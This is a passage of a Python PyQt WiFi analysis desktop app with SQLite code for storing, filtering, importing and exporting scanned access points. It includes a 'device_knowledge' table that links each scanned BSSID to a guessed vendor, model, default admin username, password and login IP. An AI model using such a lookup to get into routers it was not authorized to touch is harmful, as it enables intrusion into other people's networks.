        return page

    def refresh_db_page(self):
        """刷新数据库概览与记录表。"""
        conn = wdb.connect_db(self.db_path)  # 确保 networks/scan_history 表存在
        try:
            self._knowledge_ensure_cols(conn)
            n_net = conn.execute("SELECT COUNT(*) FROM networks").fetchone()[0]
            n_hist = conn.execute("SELECT COUNT(*) FROM scan_history").fetchone()[0]
            try:
                n_know = conn.execute("SELECT COUNT(*) FROM device_knowledge").fetchone()[0]
            except sqlite3.Error:
                n_know = 0
            rows = conn.execute(
                "SELECT ssid, bssid, band, channel, rssi, security, is_present, "
                "COALESCE(last_seen,'') FROM networks ORDER BY is_present DESC, "
                "rssi DESC").fetchall()
            krows = conn.execute(
                "SELECT ssid, bssid, vendor, model, default_username, "
                "default_password, login_ip, confidence "
                "FROM device_knowledge ORDER BY created_at DESC").fetchall()
        except sqlite3.Error as e:
            conn.close()
            self.db_info.setText(f"数据库打开失败: {e}")
            return
        conn.close()

        size = os.path.getsize(self.db_path)
        size_txt = f"{size/1024:.0f} KB" if size < 1024 * 1024 else f"{size/1024/1024:.1f} MB"
        self.db_info.setText(
            f"路径: {os.path.abspath(self.db_path)}\n"
            f"文件大小: <span style='color:#34d399'>{size_txt}</span>    "
            f"网络记录: <span style='color:#34d399'>{n_net}</span>    "
            f"快照轮数: <span style='color:#34d399'>{n_hist}</span>    "
            f"识别经验: <span style='color:#34d399'>{n_know}</span>")
        self.db_info.setTextFormat(Qt.RichText)

        self.db_table.setRowCount(0)
        for r in rows:
            i = self.db_table.rowCount()
            self.db_table.insertRow(i)
            vals = [str(r[0] or ""), str(r[1] or ""), str(r[2] or ""),
                    str(r[3] or ""), str(r[4] or ""), str(r[5] or ""),
                    "在线" if r[6] else "离线", str(r[7] or "")]
            for j, v in enumerate(vals):
                it = QTableWidgetItem(v)
                if j == 6:
                    it.setForeground(self._color_for(
                        "#34d399" if r[6] else "#8b93a7"))
                if j == 0 and not r[6]:
                    it.setForeground(self._color_for("#8b93a7"))
                self.db_table.setItem(i, j, it)
        self.db_count_lbl.setText(f"共 {len(rows)} 条记录")

        self.db_know_table.setRowCount(0)
        for r in krows:
            i = self.db_know_table.rowCount()
            self.db_know_table.insertRow(i)
            for j, v in enumerate(r[:8]):
                self.db_know_table.setItem(i, j, QTableWidgetItem(str(v or "")))
        self.db_kcount_lbl.setText(f"共 {len(krows)} 条经验")

    def _db_manual_save(self):
        """手动录入/更新一条网络记录（以 BSSID 为主键）。"""
        ssid = self.db_ssid.text().strip()
        bssid = self.db_bssid.text().strip().lower()
        if not bssid:
            self._db_set_hint("BSSID 不能为空", error=True)
            return
        if not re.fullmatch(r"([0-9a-f]{2}:){5}[0-9a-f]{2}", bssid):
            self._db_set_hint("BSSID 格式应为 AA:BB:CC:DD:EE:FF", error=True)
            return
        band = self.db_band.currentText()
        ch_txt = self.db_channel.text().strip() or "0"
        rssi_txt = self.db_rssi.text().strip() or "0"
        try:
            channel = int(ch_txt)
            rssi = int(rssi_txt)
        except ValueError:
            self._db_set_hint("信道/信号必须为数字", error=True)
            return
        security = self.db_security.currentText()
        is_hidden = 1 if self.db_hidden.isChecked() else 0
        now = wdb.now_str()
        try:
            conn = db_connect(self.db_path)
            old = conn.execute(
                "SELECT bssid FROM networks WHERE bssid=?", (bssid,)).fetchone()
            if old:
                conn.execute(
                    "UPDATE networks SET ssid=?, rssi=?, channel=?, band=?, "
                    "security=?, is_hidden=?, last_seen=?, is_present=1 WHERE bssid=?",
                    (ssid, rssi, channel, band, security, is_hidden, now, bssid))
                op = "更新"
            else:
                conn.execute(
                    "INSERT INTO networks (bssid, ssid, rssi, channel, second_channel, "
                    "band, phy_mode, security, is_hidden, first_seen, last_seen, "
                    "seen_count, is_present) VALUES (?,?,?,?,0,?,?,?,?,?,?,1,1)",
                    (bssid, ssid, rssi, channel, band, "", security, is_hidden,
                     now, now))
                op = "新增"
            conn.commit()
            conn.close()
        except sqlite3.Error as e:
            self._db_set_hint(f"写入失败: {e}", error=True)
            return
        self._db_set_hint(f"{op}成功: {ssid or '(隐藏)'} ({bssid})")
        self.refresh_db_page()
        self.refresh_stats()
        self.refresh_networks()

    def _db_set_hint(self, msg, error=False):
        self.db_hint.setText(msg)
        self.db_hint.setStyleSheet(
            f"color: {'#f87171' if error else '#34d399'};")

    # ---- 数据库全局导出 / 导入 ----
    def _db_export_all(self):
        """把整个数据库（网络记录 + 快照历史 + 经验库）导出为独立 .db 文件。"""
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        default = os.path.join(
            os.path.dirname(os.path.abspath(self.db_path)),
            f"wifi_db_export_{ts}.db")
        path, _ = QFileDialog.getSaveFileName(
            self, "导出全部数据", default, "SQLite 数据库 (*.db)")
        if not path:
            return
        src = dst = None
        try:
            src = db_connect(self.db_path)
            dst = sqlite3.connect(path)
            src.backup(dst)
            dst.commit()
            n_net = src.execute("SELECT COUNT(*) FROM networks").fetchone()[0]
            n_hist = src.execute("SELECT COUNT(*) FROM scan_history").fetchone()[0]
            try:
                n_know = src.execute(
                    "SELECT COUNT(*) FROM device_knowledge").fetchone()[0]
            except sqlite3.Error:
                n_know = 0
        except (sqlite3.Error, OSError) as e:
            self._db_set_hint(f"导出失败: {e}", error=True)
            return
        finally:
            for c in (src, dst):
                if c is not None:
                    try:
                        c.close()
                    except sqlite3.Error:
                        pass
        size = os.path.getsize(path) / 1024
        self._db_set_hint(
            f"已导出 {os.path.basename(path)}（{size:.0f} KB）："
            f"网络 {n_net} 条 / 快照 {n_hist} 条 / 经验 {n_know} 条")

    def _db_import_all(self):
        """从另一个 .db 文件合并数据（网络记录与经验库按 BSSID 覆盖更新）。"""
        start_dir = os.path.dirname(os.path.abspath(self.db_path))
        path, _ = QFileDialog.getOpenFileName(
            self, "导入数据", start_dir,
            "SQLite 数据库 (*.db *.sqlite *.sqlite3);;所有文件 (*.*)")
        if not path:
            return
        if os.path.abspath(path) == os.path.abspath(self.db_path):
            self._db_set_hint("不能导入当前正在使用的数据库文件", error=True)
            return
        if QMessageBox.question(
                self, "导入数据",
                f"将把 {os.path.basename(path)} 中的网络记录、快照历史与经验库"
                "合并到当前数据库（同 BSSID 以导入文件为准）。是否继续？"
        ) != QMessageBox.Yes:
            return
        conn = None
        try:
            conn = wdb.connect_db(self.db_path)
            self._knowledge_ensure_cols(conn)
            conn.execute("ATTACH DATABASE ? AS src", (path,))
            stats = {}
            # networks / device_knowledge 以 BSSID 为主键，覆盖合并
            for table in ("networks", "device_knowledge"):
                main_cols = [r[1] for r in conn.execute(
                    f"PRAGMA table_info({table})")]
                src_cols = [r[1] for r in conn.execute(
                    f"PRAGMA src.table_info({table})")]
                cols = [c for c in main_cols if c in src_cols]
                if not cols:
                    continue
                col_sql = ", ".join(cols)
                conn.execute(
                    f"INSERT OR REPLACE INTO {table} ({col_sql}) "
                    f"SELECT {col_sql} FROM src.{table}")
                stats[table] = conn.execute(
                    f"SELECT COUNT(*) FROM src.{table}").fetchone()[0]
            # scan_history 无业务主键，按扫描时间去重后追加
            try:
                cols = [c for c in
                        [r[1] for r in conn.execute("PRAGMA table_info(scan_history)")]
                        if c in [r[1] for r in conn.execute(
                            "PRAGMA src.table_info(scan_history)")] and c != "id"]
                if cols:
                    col_sql = ", ".join(cols)
                    before = conn.execute(
                        "SELECT COUNT(*) FROM scan_history").fetchone()[0]
                    conn.execute(
                        f"INSERT INTO scan_history ({col_sql}) "
                        f"SELECT {col_sql} FROM src.scan_history h "
                        f"WHERE NOT EXISTS (SELECT 1 FROM main.scan_history m "
                        f"WHERE m.scanned_at = h.scanned_at)")
                    stats["scan_history"] = conn.execute(
                        "SELECT COUNT(*) FROM scan_history").fetchone()[0] - before
            except sqlite3.Error:
                pass
            conn.commit()
            conn.execute("DETACH DATABASE src")
        except sqlite3.Error as e:
            self._db_set_hint(f"导入失败: {e}", error=True)
            return
        finally:
            if conn is not None:
                try:
                    conn.close()
                except sqlite3.Error:
                    pass
        self._db_set_hint(
            f"导入完成：网络 {stats.get('networks', 0)} 条 / "
            f"经验 {stats.get('device_knowledge', 0)} 条 / "
            f"新增快照 {stats.get('scan_history', 0)} 条")
        self.refresh_db_page()
        self.refresh_all()

    def _db_selected_bssids(self, table):
        """取表格当前选中行的 BSSID 列表（第 1 列）。"""
        rows = sorted({idx.row() for idx in table.selectedIndexes()})
        out = []
        for r in rows:
            it = table.item(r, 1)
            if it and it.text():
                out.append(it.text().strip().lower())
        return out

    def _db_delete_selected(self):
        bssids = self._db_selected_bssids(self.db_table)
        if not bssids:
            self._db_set_hint("请先选中要删除的记录", error=True)
            return
        if QMessageBox.question(
                self, "删除记录",
                f"确定删除 {len(bssids)} 条网络记录吗？\n"
                "仅删除本地数据库记录，不影响开发板扫描。") != QMessageBox.Yes:
            return
        try:
            conn = db_connect(self.db_path)
            conn.executemany("DELETE FROM networks WHERE bssid=?", [(b,) for b in bssids])
            conn.commit()
            conn.close()
        except sqlite3.Error as e:
            self._db_set_hint(f"删除失败: {e}", error=True)
            return
        self._db_set_hint(f"已删除 {len(bssids)} 条记录")
        self.refresh_db_page()
        self.refresh_stats()
        self.refresh_networks()

    def _db_delete_knowledge(self):
        bssids = self._db_selected_bssids(self.db_know_table)
        if not bssids:
            self._db_set_hint("请先选中要删除的经验记录", error=True)
            return
        if QMessageBox.question(
                self, "删除经验",
                f"确定删除 {len(bssids)} 条识别经验吗？\n"
                "删除后将无法复用已保存的识别结果。") != QMessageBox.Yes:
            return
        try:
            conn = db_connect(self.db_path)
            self._knowledge_ensure_cols(conn)
            conn.executemany(
                "DELETE FROM device_knowledge WHERE bssid=?", [(b,) for b in bssids])
            conn.commit()
            conn.close()
        except sqlite3.Error as e:
            self._db_set_hint(f"删除失败: {e}", error=True)
            return
        self._db_set_hint(f"已删除 {len(bssids)} 条经验")
        self.refresh_db_page()

    # ---- 数据库管理：右键菜单 ----
    def _db_table_menu(self, pos):
        """网络记录表右键菜单：编辑/新增/删除。"""
        menu = QMenu(self)
        row = self.db_table.rowAt(pos.y())
        has_row = row >= 0
        if has_row:
            menu.addAction("编辑此记录（载入到录入表单）",
                           lambda: self._db_edit_row(row))
            menu.addAction("删除此记录",
                           lambda: self._db_delete_row(row))
            menu.addSeparator()
        menu.addAction("新增记录（清空表单）", self._db_form_clear)
        menu.addAction("刷新列表", self.refresh_db_page)
        menu.exec(self.db_table.viewport().mapToGlobal(pos))

    def _db_know_menu(self, pos):
        """经验库表右键菜单：编辑/新增/删除。"""
        menu = QMenu(self)
        row = self.db_know_table.rowAt(pos.y())
        if row >= 0:
            menu.addAction("编辑此经验（载入到录入表单）",
                           lambda: self._db_know_edit_row(row))
            menu.addAction("删除此经验",
                           lambda: self._db_delete_knowledge_row(row))
            menu.addSeparator()
        menu.addAction("新增经验（清空表单）", self._db_know_form_clear)
        menu.addAction("刷新列表", self.refresh_db_page)
        menu.exec(self.db_know_table.viewport().mapToGlobal(pos))

    def _db_edit_row(self, row):
        """把选中行的内容载入手动录入表单，便于修改后保存。"""
        def cell(c):
            it = self.db_table.item(row, c)
            return it.text() if it else ""
        self.db_ssid.setText(cell(0))
        self.db_bssid.setText(cell(1))
        band = cell(2)
        idx = self.db_band.findText(band)
        self.db_band.setCurrentIndex(idx if idx >= 0 else 0)
        self.db_channel.setText(cell(3))
        self.db_rssi.setText(cell(4))
        sec = cell(5)
        idx = self.db_security.findText(sec)
        self.db_security.setCurrentIndex(idx if idx >= 0 else 0)
        self.db_hidden.setChecked(False)
        self.db_table.selectRow(row)
        self._db_set_hint(f"已载入记录 {cell(1)}，可修改后保存")

    def _db_delete_row(self, row):
        bssid = self.db_table.item(row, 1).text().strip().lower()
        if QMessageBox.question(
                self, "删除记录",
                f"确定删除该记录（{bssid}）吗？") != QMessageBox.Yes:
            return
        try:
            conn = db_connect(self.db_path)
            conn.execute("DELETE FROM networks WHERE bssid=?", (bssid,))
            conn.commit()
            conn.close()
        except sqlite3.Error as e:
            self._db_set_hint(f"删除失败: {e}", error=True)
            return
        self._db_set_hint(f"已删除 {bssid}")
        self.refresh_db_page()
        self.refresh_stats()
        self.refresh_networks()

    def _db_delete_knowledge_row(self, row):
        bssid = self.db_know_table.item(row, 1).text().strip().lower()
        if QMessageBox.question(
                self, "删除经验", f"确定删除该条经验（{bssid}）吗？") != QMessageBox.Yes:
            return
        try:
            conn = db_connect(self.db_path)
            self._knowledge_ensure_cols(conn)
            conn.execute("DELETE FROM device_knowledge WHERE bssid=?", (bssid,))
            conn.commit()
            conn.close()
        except sqlite3.Error as e:
            self._db_set_hint(f"删除失败: {e}", error=True)
            return
        self._db_set_hint(f"已删除经验 {bssid}")
        self.refresh_db_page()

    def _db_form_clear(self):
        """清空手动录入表单，准备新增记录。"""
        self.db_ssid.clear()
        self.db_bssid.clear()
        self.db_channel.setText("1")
        self.db_rssi.setText("-50")
        self.db_hidden.setChecked(False)
        self.db_bssid.setFocus()
        self._db_set_hint("请填写新记录，然后点击保存录入")

    # ---- 经验库：手动录入 / 右键编辑 ----
    def _db_know_save(self):
        """保存一条经验（以 BSSID 为主键，存在则更新）。"""
        ssid = self.kn_ssid.text().strip()
        bssid = self.kn_bssid.text().strip().lower()
        if not bssid:
            self._db_set_hint("经验 BSSID 不能为空", error=True)
            return
        if not re.fullmatch(r"([0-9a-f]{2}:){5}[0-9a-f]{2}", bssid):
            self._db_set_hint("经验 BSSID 格式应为 AA:BB:CC:DD:EE:FF", error=True)
            return
        vendor = self.kn_vendor.text().strip()
        model = self.kn_model.text().strip()
        user = self.kn_user.text().strip()
        pwd = self.kn_pwd.text().strip()
        login_ip = normalize_admin_url(self.kn_login_ip.text())
        conf = self.kn_conf.currentText()
        now = wdb.now_str()
        try:
            conn = db_connect(self.db_path)
            self._knowledge_ensure_cols(conn)
            old = conn.execute(
                "SELECT bssid FROM device_knowledge WHERE bssid=?", (bssid,)).fetchone()
            if old:
                conn.execute(
                    "UPDATE device_knowledge SET ssid=?, vendor=?, model=?, "
                    "default_username=?, default_password=?, login_ip=?, "
                    "confidence=?, raw=?, created_at=? WHERE bssid=?",
                    (ssid, vendor, model, user, pwd, login_ip, conf,
                     f"manual:{now}", now, bssid))
                op = "更新"
            else:
                conn.execute(
                    "INSERT INTO device_knowledge (bssid, ssid, vendor, model, "
                    "device_type, default_username, default_password, login_ip, "
                    "confidence, basis, raw, created_at) VALUES (?,?,?,?,?,?,?,?,?,?,?,?)",
                    (bssid, ssid, vendor, model, "", user, pwd, login_ip, conf,
                     "手动录入", f"manual:{now}", now))
                op = "新增"
            conn.commit()
            conn.close()
        except sqlite3.Error as e:
            self._db_set_hint(f"经验保存失败: {e}", error=True)
            return
        self._db_set_hint(f"经验{op}成功: {ssid or '(隐藏)'} ({bssid})")
        self.refresh_db_page()

    def _db_know_edit_row(self, row):
        """把选中行载入经验录入表单，便于修改后保存。"""
        def cell(c):
            it = self.db_know_table.item(row, c)
            return it.text() if it else ""
        self.kn_ssid.setText(cell(0))
        self.kn_bssid.setText(cell(1))
        self.kn_vendor.setText(cell(2))
        self.kn_model.setText(cell(3))
        self.kn_user.setText(cell(4))
        self.kn_pwd.setText(cell(5))
        self.kn_login_ip.setText(cell(6))
        conf = cell(7)
        idx = self.kn_conf.findText(conf)
        self.kn_conf.setCurrentIndex(idx if idx >= 0 else 0)
        self.db_know_table.selectRow(row)
        self._db_set_hint(f"已载入经验 {cell(1)}，可修改后保存")

    def _db_know_form_clear(self):
        """清空经验录入表单，准备新增。"""
        self.kn_ssid.clear()
        self.kn_bssid.clear()
        self.kn_vendor.clear()
        self.kn_model.clear()
        self.kn_user.clear()
        self.kn_pwd.clear()
        self.kn_login_ip.clear()
        self.kn_conf.setCurrentIndex(0)
        self.kn_bssid.setFocus()
        self._db_set_hint("请填写新经验，然后点击保存经验")

    def _build_settings_page(self):
        page = QWidget()
        lay = QVBoxLayout(page)
        lay.setContentsMargins(16, 14, 16, 14)
        lay.setSpacing(12)

        title = QLabel("设置")
        title.setStyleSheet("font-size: 22px; font-weight: 700; color: #a5b4fc;")
        lay.addWidget(title)

        card, cl = self._make_card("在线模型 (设备识别 API)")
        cfg = load_config()

        row = QHBoxLayout()
        row.addWidget(QLabel("API 地址:"))
        self.cfg_base = QLineEdit(cfg["base_url"])
        row.addWidget(self.cfg_base, 1)
        cl.addLayout(row)

        row = QHBoxLayout()
        row.addWidget(QLabel("API Key:"))
        self.cfg_key = QLineEdit(cfg["api_key"])
        self.cfg_key.setEchoMode(QLineEdit.Password)
        self.cfg_key.setPlaceholderText("sk-...")
        row.addWidget(self.cfg_key, 1)
        cl.addLayout(row)

        row = QHBoxLayout()
        row.addWidget(QLabel("模型:"))
        self.cfg_model = QLineEdit(cfg["model"])
        row.addWidget(self.cfg_model, 1)
        cl.addLayout(row)

        btn_save = QPushButton("保存配置")
        btn_save.setObjectName("primary")
        btn_save.clicked.connect(self._save_settings)
        cl.addWidget(btn_save)
        self.cfg_hint = QLabel("")
        self.cfg_hint.setObjectName("muted")
        cl.addWidget(self.cfg_hint)
        lay.addWidget(card)

        lay.addStretch(1)
        return page

    def _save_settings(self):
        cfg = {
            "base_url": self.cfg_base.text().strip() or DEFAULT_AI["base_url"],
            "api_key": self.cfg_key.text().strip(),
            "model": self.cfg_model.text().strip() or DEFAULT_AI["model"],
        }
        try:
            save_config(cfg)
            self.cfg_hint.setText("已保存")
            self.cfg_hint.setStyleSheet("color: #34d399;")
        except OSError as e:
            self.cfg_hint.setText(f"保存失败: {e}")
            self.cfg_hint.setStyleSheet("color: #f87171;")

    def _build_network_page(self):
        page = QWidget()
        outer = QVBoxLayout(page)
        outer.setContentsMargins(16, 14, 16, 14)
        outer.setSpacing(12)

        # 标题
        head = QHBoxLayout()
        title = QLabel("WiFi 分析台")
        title.setStyleSheet("font-size: 24px; font-weight: 700; color: #a5b4fc;")
        sub = QLabel("本地离线分析 · Qt 桌面软件")
        sub.setObjectName("muted")
        dbp = QLabel(f"数据库: {os.path.abspath(self.db_path)}")
        dbp.setObjectName("muted")
        head.addWidget(title)
        head.addSpacing(12)
        head.addWidget(sub)
        head.addStretch(1)
        head.addWidget(dbp)
        outer.addLayout(head)

        # 统计卡片
        self.card_stats, sl = self._make_card("统计概览")
        self.lbl_stats = QLabel("加载中…")
        self.lbl_stats.setObjectName("muted")
        self.lbl_stats.setWordWrap(True)
        sl.addWidget(self.lbl_stats)
        outer.addWidget(self.card_stats)

        # 搜索与过滤卡片
        self.card_search, fl = self._make_card("搜索与过滤")

        row1 = QHBoxLayout()
        row1.addWidget(QLabel("名称(SSID):"))
        self.var_q = QLineEdit()
        self.var_q.setPlaceholderText("按名称搜索…")
        self.var_q.setMinimumWidth(280)
        self.var_q.returnPressed.connect(self.refresh_all)
        row1.addWidget(self.var_q)
        self.var_exact = QCheckBox("精确匹配")
        self.var_exact.toggled.connect(self.refresh_networks)
        row1.addWidget(self.var_exact)
        btn_search = QPushButton("搜索")
        btn_search.setObjectName("primary")
        btn_search.clicked.connect(self.refresh_all)
        row1.addWidget(btn_search)
        btn_reset = QPushButton("重置")
        btn_reset.clicked.connect(self.reset_filters)
        row1.addWidget(btn_reset)
        row1.addStretch(1)
        fl.addLayout(row1)

        row2 = QHBoxLayout()
        row2.addWidget(QLabel("频段:"))
        self.var_band = QComboBox()
        self.var_band.addItems(["全部", "2.4 GHz", "5 GHz"])
        self.var_band.currentTextChanged.connect(lambda _: self.refresh_networks())
        row2.addWidget(self.var_band)

        row2.addWidget(QLabel("加密:"))
        self.var_sec = QComboBox()
        self.var_sec.addItems(["全部", "Open", "WPA PSK", "WPA2 PSK",
                               "WPA/WPA2 PSK", "WPA2/WPA3 PSK", "WPA3"])
        self.var_sec.currentTextChanged.connect(lambda _: self.refresh_networks())
        row2.addWidget(self.var_sec)

        row2.addWidget(QLabel("信道:"))
        self.var_ch = QLineEdit()
        self.var_ch.setFixedWidth(50)
        self.var_ch.returnPressed.connect(self.refresh_networks)
        row2.addWidget(self.var_ch)

        row2.addWidget(QLabel("最小信号:"))
        self.var_rssi = QLineEdit()
        self.var_rssi.setFixedWidth(60)
        self.var_rssi.returnPressed.connect(self.refresh_networks)
        row2.addWidget(self.var_rssi)

        self.var_present = QCheckBox("仅当前可见")
        self.var_present.toggled.connect(self.refresh_networks)
        row2.addWidget(self.var_present)
        row2.addStretch(1)
        fl.addLayout(row2)

        row3 = QHBoxLayout()
        btn_csv = QPushButton("导出 CSV")
        btn_csv.clicked.connect(lambda: self.export("csv"))
        btn_json = QPushButton("导出 JSON")
        btn_json.clicked.connect(lambda: self.export("json"))
        btn_dedup = QPushButton("去重检查")
        btn_dedup.setObjectName("danger")
        btn_dedup.clicked.connect(self.dedup)
        row3.addWidget(btn_csv)
        row3.addWidget(btn_json)
        row3.addWidget(btn_dedup)
        row3.addStretch(1)
        fl.addLayout(row3)
        outer.addWidget(self.card_search)

        # 表格卡片
        self.card_tbl = QFrame()
        self.card_tbl.setObjectName("card")
        tl = QVBoxLayout(self.card_tbl)
        tl.setContentsMargins(14, 10, 14, 12)
        tl.setSpacing(8)
        tbl_head = QHBoxLayout()
        ttl = QLabel("网络列表")
        ttl.setObjectName("cardTitle")
        tbl_head.addWidget(ttl)
        self.lbl_sort = QLabel("")
        self.lbl_sort.setObjectName("sortHint")
        tbl_head.addWidget(self.lbl_sort)
        tbl_head.addStretch(1)
        tl.addLayout(tbl_head)
        self.table = QTableWidget(0, len(TABLE_HEADERS))
        self.table.setHorizontalHeaderLabels(TABLE_HEADERS)
        self.table.setAlternatingRowColors(True)
        self.table.setSelectionBehavior(QAbstractItemView.SelectRows)
        self.table.setSelectionMode(QAbstractItemView.ExtendedSelection)
        self.table.setEditTriggers(QAbstractItemView.NoEditTriggers)
        self.table.verticalHeader().setVisible(False)
        self.table.setSortingEnabled(False)  # 手动排序（数值/文本感知）
        self.table.itemClicked.connect(self._dev_click_keep)
        self.table.itemDoubleClicked.connect(self._dev_double_unselect)
        self._sort_col = None
        self._sort_desc = False
        hdr = self.table.horizontalHeader()
        hdr.setSectionResizeMode(QHeaderView.Interactive)
        hdr.setSectionResizeMode(1, QHeaderView.Stretch)  # SSID 拉伸
        hdr.setSortIndicatorShown(True)
        hdr.setSectionsClickable(True)
        hdr.sectionClicked.connect(self._on_header_click)
        widths = {"present": 60, "ssid": 160, "bssid": 150, "band": 95, "channel": 55,
                  "rssi": 70, "security": 130, "phy": 90, "first_seen": 155,
                  "last_seen": 155, "seen_count": 60}
        for i, c in enumerate(TABLE_COLS):
            self.table.setColumnWidth(i, widths[c])
        tl.addWidget(self.table)
        outer.addWidget(self.card_tbl, 1)

        self.lbl_total = QLabel("")
        self.lbl_total.setObjectName("muted")
        outer.addWidget(self.lbl_total)
        return page

    # ---- 数据 ----
    def _filter_params(self):
        name = self.var_q.text().strip() or None
        band = self.var_band.currentText()
        sec = self.var_sec.currentText()
        ch = self.var_ch.text().strip()
        rssi = self.var_rssi.text().strip()
        return {
            "name": name,
            "exact": self.var_exact.isChecked(),
            "band": band if band and band != "全部" else None,
            "security": sec if sec and sec != "全部" else None,
            "channel": int(ch) if ch.isdigit() else None,
            "min_rssi": int(rssi) if rssi.lstrip("-").isdigit() else None,
            "present_only": self.var_present.isChecked(),
        }

    def refresh_all(self):
        self.refresh_stats()
        self.refresh_networks()

    def refresh_stats(self):
        try:
            conn = db_connect(self.db_path)
            total, present = conn.execute(
                "SELECT COUNT(*), SUM(is_present) FROM networks").fetchone()
            total = total or 0
            present = present or 0
            avg = conn.execute(
                "SELECT AVG(rssi) FROM networks WHERE is_present=1").fetchone()[0]
            hist = conn.execute("SELECT COUNT(*) FROM scan_history").fetchone()[0]
            bands = conn.execute(
                "SELECT band, COUNT(*) FROM networks GROUP BY band ORDER BY 2 DESC").fetchall()
            secs = conn.execute(
                "SELECT security, COUNT(*) FROM networks GROUP BY security ORDER BY 2 DESC").fetchall()
            conn.close()
            band_txt = " · ".join(f"{b or '(未知)'}: <span style='color:#34d399'>{c}</span>" for b, c in bands) or "—"
            sec_txt = " · ".join(f"{s or '(未知)'}: <span style='color:#34d399'>{c}</span>" for s, c in secs) or "—"
            avg_txt = f"{avg:.0f} dBm" if present else "—"
            self.lbl_stats.setText(
                f"累计发现 AP: <span style='color:#34d399'>{total}</span>    "
                f"当前可见: <span style='color:#34d399'>{present}</span>    "
                f"平均信号: <span style='color:#34d399'>{avg_txt}</span>    "
                f"历史快照轮数: <span style='color:#34d399'>{hist}</span>\n"
                f"按频段: {band_txt}\n按加密: {sec_txt}")
        except sqlite3.Error:
            self.lbl_stats.setText("数据库不可用")

    def refresh_networks(self):
        f = self._filter_params()
        try:
            conn = db_connect(self.db_path)
            sql = ("SELECT bssid, ssid, band, channel, second_channel, rssi, phy_mode, "
                   "security, is_hidden, first_seen, last_seen, seen_count, is_present "
                   "FROM networks WHERE 1=1")
            params = []
            if f["name"]:
                op = "=" if f["exact"] else "LIKE"
                val = f["name"] if f["exact"] else f"%{f['name']}%"
                sql += f" AND ssid {op} ? COLLATE NOCASE"
                params.append(val)
            if f["band"]:
                sql += " AND band = ?"
                params.append(f["band"])
            if f["security"]:
                sql += " AND security LIKE ?"
                params.append(f"%{f['security']}%")
            if f["channel"] is not None:
                sql += " AND channel = ?"
                params.append(f["channel"])
            if f["min_rssi"] is not None:
                sql += " AND rssi >= ?"
                params.append(f["min_rssi"])
            if f["present_only"]:
                sql += " AND is_present = 1"
            sql += " ORDER BY band, channel, rssi DESC LIMIT 2000"
            self._rows = conn.execute(sql, params).fetchall()
            conn.close()
        except sqlite3.Error as e:
            QMessageBox.critical(self, "错误", f"查询失败: {e}")
            return

        self._fill_table()

    def _row_key(self, row, col):
        """返回某列的排序键。数值列（状态/信道/信号/次数）按数值，其余按文本。"""
        idx = {0: 12, 1: 1, 2: 0, 3: 2, 4: 3, 5: 5, 6: 7, 7: 6,
               8: 9, 9: 10, 10: 11}[col]
        v = row[idx]
        if col in (0, 4, 5, 10):
            return (v if v is not None else -1e9,)
        return (str(v or "").lower(),)

    def _on_header_click(self, col):
        """点击表头排序：同列切换升/降序，新列默认升序。"""
        if self._sort_col == col:
            self._sort_desc = not self._sort_desc
        else:
            self._sort_col = col
            self._sort_desc = False
        self._fill_table()
        hdr = self.table.horizontalHeader()
        order = Qt.DescendingOrder if self._sort_desc else Qt.AscendingOrder
        hdr.setSortIndicator(col, order)
        name = TABLE_HEADERS[col]
        if self._sort_desc:
            self.lbl_sort.setText(f"按「{name}」从大到小 ▼")
        else:
            self.lbl_sort.setText(f"按「{name}」从小到大 ▲")

    def _fill_table(self):
        rows = self._rows
        if self._sort_col is not None:
            rows = sorted(rows, key=lambda r: self._row_key(r, self._sort_col),
                          reverse=self._sort_desc)
        self.table.setSortingEnabled(False)
        self.table.setRowCount(len(rows))
        for row, r in enumerate(rows):
            (bssid, ssid, band, channel, _sc, rssi, phy, security, _hid,
             first, last, seen, present) = r
            status = "●" if present else "○"
            cells = (status, ssid or "(隐藏网络)", bssid, band or "", str(channel or ""),
                     f"{rssi} dBm" if rssi is not None else "—", security or "",
                     phy or "", str(first or "")[:19], str(last or "")[:19], str(seen or ""))
            for col, val in enumerate(cells):
                item = QTableWidgetItem(val)
                if col == 0:
                    item.setForeground(QColor(GREEN if present else OFF))
                    item.setTextAlignment(Qt.AlignCenter)
                elif col == 1:
                    item.setFont(QFont("Microsoft YaHei UI", 10, QFont.Bold))
                self.table.setItem(row, col, item)
        self.lbl_total.setText(f"共 {len(rows)} 条记录")

    def reset_filters(self):
        self.var_q.clear()
        self.var_exact.setChecked(False)
        self.var_band.setCurrentIndex(0)
        self.var_sec.setCurrentIndex(0)
        self.var_ch.clear()
        self.var_rssi.clear()
        self.var_present.setChecked(False)
        self.refresh_all()

    def _export_rows(self):
        f = self._filter_params()
        conn = db_connect(self.db_path)
        sql = ("SELECT bssid, ssid, band, channel, second_channel, rssi, phy_mode, "
               "security, is_hidden, first_seen, last_seen, seen_count, is_present "
               "FROM networks WHERE 1=1")
        params = []
        if f["name"]:
            op = "=" if f["exact"] else "LIKE"
            val = f["name"] if f["exact"] else f"%{f['name']}%"
            sql += f" AND ssid {op} ? COLLATE NOCASE"
            params.append(val)
        if f["band"]:
            sql += " AND band = ?"
            params.append(f["band"])
        if f["security"]:
            sql += " AND security LIKE ?"
            params.append(f"%{f['security']}%")
        if f["channel"] is not None:
            sql += " AND channel = ?"
            params.append(f["channel"])
        if f["min_rssi"] is not None:
            sql += " AND rssi >= ?"
            params.append(f["min_rssi"])
        if f["present_only"]:
            sql += " AND is_present = 1"
        sql += " ORDER BY band, channel, rssi DESC"
        rows = conn.execute(sql, params).fetchall()
        conn.close()
        return rows

    def export(self, fmt):
        rows = self._export_rows()
        if not rows:
            QMessageBox.information(self, "导出", "没有可导出的记录")
            return
        cols = ("bssid", "ssid", "band", "channel", "second_channel", "rssi",
                "phy_mode", "security", "is_hidden", "first_seen", "last_seen",
                "seen_count", "is_present")
        path, _ = QFileDialog.getSaveFileName(
            self, "导出扫描数据", f"scan_networks.{fmt}",
            f"{fmt.upper()} 文件 (*.{fmt})")
        if not path:
            return
        try:
            if fmt == "csv":
                def esc(v):
                    s = str(v if v is not None else "")
                    return (f'"{s.replace(chr(34), chr(34) * 2)}"'
                            if any(c in s for c in ',"\n') else s)
                with open(path, "w", encoding="utf-8-sig", newline="") as f:
                    f.write(",".join(cols) + "\n")
                    for r in rows:
                        f.write(",".join(esc(v) for v in r) + "\n")
            else:
                data = [dict(zip(cols, r)) for r in rows]
                with open(path, "w", encoding="utf-8") as f:
                    json.dump(data, f, ensure_ascii=False, indent=2)
            QMessageBox.information(self, "导出", f"已导出 {len(rows)} 条记录 ->\n{path}")
        except OSError as e:
            QMessageBox.critical(self, "错误", f"导出失败: {e}")

